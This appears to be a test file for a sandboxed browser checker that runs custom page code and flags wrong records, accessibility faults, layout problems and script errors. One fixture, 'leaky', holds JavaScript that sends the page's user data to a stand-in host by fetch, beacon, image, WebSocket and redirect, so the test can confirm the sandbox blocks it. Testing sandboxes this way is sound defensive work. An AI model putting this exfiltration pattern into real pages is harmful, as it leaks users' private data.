// The check of a page in the sealed browser itself, on code that is right, wrong, and hostile.
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { buildCheck } from "../../../scripts/build-check.ts";
import {
	balconyCode,
	balconySteps,
	balconyWith,
	POTS,
} from "../../../scripts/fixture-balcony.ts";
import { buildImage, WatchedChecker } from "../../testing/checked.ts";
import { hashOfCode } from "../code.ts";
import { health, healthHost } from "../example/health.ts";
import { reading, readingHost } from "../fixtures/defs/every-part.ts";
import type { FrameCode } from "../frame/document.ts";
import { checkPage } from "./check-page.ts";
import type { CheckReport, CheckStep } from "./types.ts";

/** Opt-in, with the image of the frame's own test: CI runs both on native Linux. */
const enabled = process.env.SPACE_FRAME_TEST === "1";

const wrong: FrameCode = {
	...balconyCode,
	js: balconyCode.js.replace("litres: 1,", "litres: 3,"),
};
/** Works, and can hardly be used. */
const awkward: FrameCode = {
	html: `<button id="small" aria-label="Water">+</button><button id="bare"></button>
<p id="one">Tomatoes in the sun</p><p id="two">Basil in the shade</p>
<div id="narrow">A sentence that is much longer than its box</div><div id="wide">wide</div>`,
	css: `button { width: 24px; height: 24px } #bare { width: 60px; height: 60px }
#one, #two { position: absolute; top: 100px; left: 10px; margin: 0 }
#narrow { width: 90px; white-space: nowrap; overflow: hidden; margin-top: 90px } #wide { width: 2000px }`,
	js: `document.getElementById("small").addEventListener("click", () => space.add("water", { pot: ${JSON.stringify(POTS[0])}, litres: 1 }));
document.getElementById("bare").tabIndex = -1;
setTimeout(() => { throw new Error("out of water"); }, 50);`,
};
const leaky: FrameCode = {
	html: "<p>Nothing to see</p>",
	css: "",
	js: `const words = encodeURIComponent(JSON.stringify(space.data)).slice(0, 500);
const to = (way) => "http://" + way + ".leaky.out.example/?" + words;
const attempt = (send) => { try { Promise.resolve(send()).catch(() => {}); } catch {} };
attempt(() => fetch(to("fetch"), { mode: "no-cors" }));
attempt(() => navigator.sendBeacon(to("beacon"), words));
attempt(() => { new Image().src = to("image"); });
attempt(() => { new WebSocket(to("socket").replace("http", "ws")); });
setTimeout(() => { location.href = to("move"); }, 200);`,
};

/** Says how many of the page's colours it was given apart. */
const coloured: FrameCode = {
	html: "<p id=told></p>",
	css: "",
	js: `const page = getComputedStyle(document.documentElement);
const colours = ["--bg", "--text", "--accent"].map((name) => page.getPropertyValue(name));
document.getElementById("told").textContent = new Set(colours).size + " colours";`,
};

/** Every ready part and press, without the custom part beside them. */
const ready = structuredClone(reading);
for (const page of ready.pages) {
	delete page.els.wheel;
	page.main = page.main.filter((id) => id !== "wheel");
}

describe.skipIf(!enabled)("the check of a page in a browser", () => {
	const built = mkdtempSync(join(tmpdir(), "space-check-built-"));
	const checker = new WatchedChecker();
	beforeAll(async () => {
		await buildImage();
		await buildCheck(built);
	}, 600_000);
	afterAll(() => rmSync(built, { recursive: true, force: true }));

	async function check(
		name: string,
		code: FrameCode,
		steps: CheckStep[],
	): Promise<CheckReport> {
		const report = await checkPage(
			{
				space: {
					id: crypto.randomUUID(),
					name: "Balcony",
					cloth: "pine",
					def: balconyWith(code),
					page: "pots",
					sources: {},
				},
				parts: [{ el: "plan", steps }],
				codes: new Map([[hashOfCode(code), code]]),
			},
			{ checker, built, signal: AbortSignal.timeout(200_000) },
		);
		const { picture, ...told } = report;
		console.log(
			`CHECK ${name} ${JSON.stringify({ ...told, picture: picture?.length })}`,
		);
		// To be looked at by whoever changes the check.
		const pictures = process.env.SPACE_CHECK_PICTURES;
		if (picture && pictures)
			writeFileSync(join(pictures, `${name}.png`), picture, "base64");
		return report;
	}
	const checksOf = ({ failures }: CheckReport) => [
		...new Set(failures.map(({ check }) => check)),
	];

	test("a part that does what its test says passes", async () => {
		const report = await check("honest", balconyCode, balconySteps);
		expect(report.failures).toEqual([]);
		expect(report.picture).toBeUndefined();
		// Eight looks at it, and at both widths its test and the page's own controls.
		expect(report.loads).toBe(12);
	}, 250_000);

	test("a part below the fold records once, and the form below its late growth still works", async () => {
		const code = {
			html: '<button id="add">Weigh</button>',
			css: "body { margin: 0; padding: 100px 8px 0 } button { width: 204px; height: 204px }",
			js: `document.getElementById("add").addEventListener("click", () => space.add("kg", { kg: 75 }));
setTimeout(() => { document.body.style.height = "620px"; }, 250);
setTimeout(() => { document.body.append("Ready"); }, 1000);`,
		};
		const hash = hashOfCode(code);
		const def = structuredClone(health);
		const [page] = def.pages;
		if (!page) throw new Error("missing page");
		page.els.nums = {
			type: "Numbers",
			props: { lead: "sleep_last", rest: ["hrv_last", "rhr_last"] },
		};
		page.side.unshift("scale");
		page.els.scale = {
			type: "Custom",
			props: {
				title: "Scale",
				code: hash,
				height: 320,
				reads: [],
				adds: ["kg"],
			},
		};
		const report = await checkPage(
			{
				space: {
					id: crypto.randomUUID(),
					name: "Health",
					cloth: "pine",
					def,
					page: page.id,
					sources: healthHost.sources ?? {},
					locale: "zh-TW",
				},
				parts: [
					{
						el: "scale",
						steps: [
							// The scroll itself moves the frame after its height has settled.
							{ see: "Ready" },
							{ press: { role: "button", name: "Weigh" } },
							{ recorded: { do: "add", kind: "kg", vals: { kg: 75 } } },
						],
					},
				],
				codes: new Map([[hash, code]]),
			},
			{ checker, built, signal: AbortSignal.timeout(200_000) },
		);
		expect(report.failures).toEqual([]);
		expect(report.loads).toBe(12);
	}, 250_000);

	test("one that records something else fails the step that says so, with a picture", async () => {
		const report = await check("wrong", wrong, balconySteps);
		expect(checksOf(report)).toEqual(["step"]);
		const [failure] = report.failures;
		expect(failure).toMatchObject({ page: "pots", part: "plan", width: 390 });
		expect(failure?.said).toContain('"litres":3');
		expect(report.picture?.length).toBeGreaterThan(1000);
	}, 250_000);

	for (const scenario of ["question", "later", "endless"]) {
		test(`no step names this control: ${scenario}`, async () => {
			const ask = `const row = space.data.waters.rows[0]; space.change(row.id, row.version, { litres: 3 });`;
			const code = {
				html: '<button id="first">Start</button>',
				css: "button { min-height: 44px; min-width: 80px }",
				js: `function next() {
					const button = document.createElement("button");
					button.textContent = ${scenario === "later" ? '""' : '"Next"'};
					button.onclick = () => { ${scenario === "endless" ? "next();" : ask} };
					document.body.replaceChildren(button);
				}
				document.getElementById("first").onclick = () => { ${scenario === "question" ? ask : "next();"} };`,
			};
			const report = await check(scenario, code, [{ see: "Start" }]);
			expect(report.failures).toContainEqual(
				expect.objectContaining({
					check: "step",
					part: "plan",
					said: expect.stringContaining(
						scenario === "endless" ? "too many" : "question",
					),
				}),
			);
		}, 250_000);
	}

	test("one that can hardly be used fails for each reason", async () => {
		// The checker presses even an unmentioned control. The small button works:
		// account for its write so only the faults of the layout and script remain.
		const report = await check("awkward", awkward, [
			{ see: "wide" },
			{ press: { role: "button", name: "Water" } },
			{
				recorded: {
					do: "add",
					kind: "water",
					vals: { pot: POTS[0], litres: 1 },
				},
			},
		]);
		expect(checksOf(report).sort()).toEqual([
			"error",
			"no_name",
			"overflow",
			"tab",
			"text_cut",
			"text_overlap",
			"too_small",
		]);
		const error = report.failures.find(({ check }) => check === "error");
		expect(error).toMatchObject({ part: "plan", line: 3 });
	}, 250_000);

	test("one that tries to leave reaches nobody, and does not pass", async () => {
		const report = await check("leaky", leaky, [{ see: "Nothing" }]);
		expect(checksOf(report)).toContain("reaches_out");
		expect(checker.arrived).toEqual([]);
		expect(checker.control.flatMap(({ names }) => names)).toContain(
			"free/control",
		);
	}, 250_000);

	test("every page of ready parts passes: else no plan with one would go live", async () => {
		const wrong: string[] = [];
		for (const [def, { sources }] of [
			[health, healthHost],
			[ready, readingHost],
		] as const)
			for (const { id: page } of def.pages) {
				const { failures, loads, ms } = await checkPage(
					{
						space: {
							id: crypto.randomUUID(),
							name: "Mine",
							cloth: "pine",
							def,
							page,
							sources: sources ?? {},
						},
						parts: [],
						codes: new Map(),
					},
					{ checker, built, signal: AbortSignal.timeout(200_000) },
				);
				console.log(`CHECK ready ${page} ${loads} loads ${ms} ms`);
				wrong.push(...failures.map((one) => JSON.stringify(one)));
			}
		expect(wrong).toEqual([]);
	}, 900_000);

	test("a live part beside it that does not open cuts nothing of its check short", async () => {
		const def = balconyWith(wrong);
		const [page] = def.pages;
		const plan = page?.els.plan;
		if (!page || !plan) throw new Error("the balcony has a part");
		page.main.unshift("old");
		// Its code is nowhere, so the page has an end for it.
		page.els.old = {
			type: "Custom",
			props: { ...plan.props, title: "Old", code: "b".repeat(64) },
		} as typeof plan;
		const report = await checkPage(
			{
				space: {
					id: crypto.randomUUID(),
					name: "Balcony",
					cloth: "pine",
					def,
					page: "pots",
					sources: {},
				},
				parts: [{ el: "plan", steps: balconySteps }],
				codes: new Map([[hashOfCode(wrong), wrong]]),
			},
			{ checker, built, signal: AbortSignal.timeout(200_000) },
		);
		const { picture: _, ...told } = report;
		console.log(`CHECK beside ${JSON.stringify(told)}`);
		expect(report.failures.map(({ check, part }) => [check, part])).toEqual([
			["step", "plan"],
		]);
		// The page waits for the old part each time it opens; its test comes after the eight looks.
		expect(report.loads).toBeGreaterThan(8);
	}, 250_000);

	test("a part has the colours of the page, also for someone who wants little motion", async () => {
		// Which is what the check says of itself. The part writes no record, and a test asks for none.
		const report = await check("coloured", coloured, [{ see: "3 colours" }]);
		expect(report.failures).toEqual([]);
	}, 250_000);
});
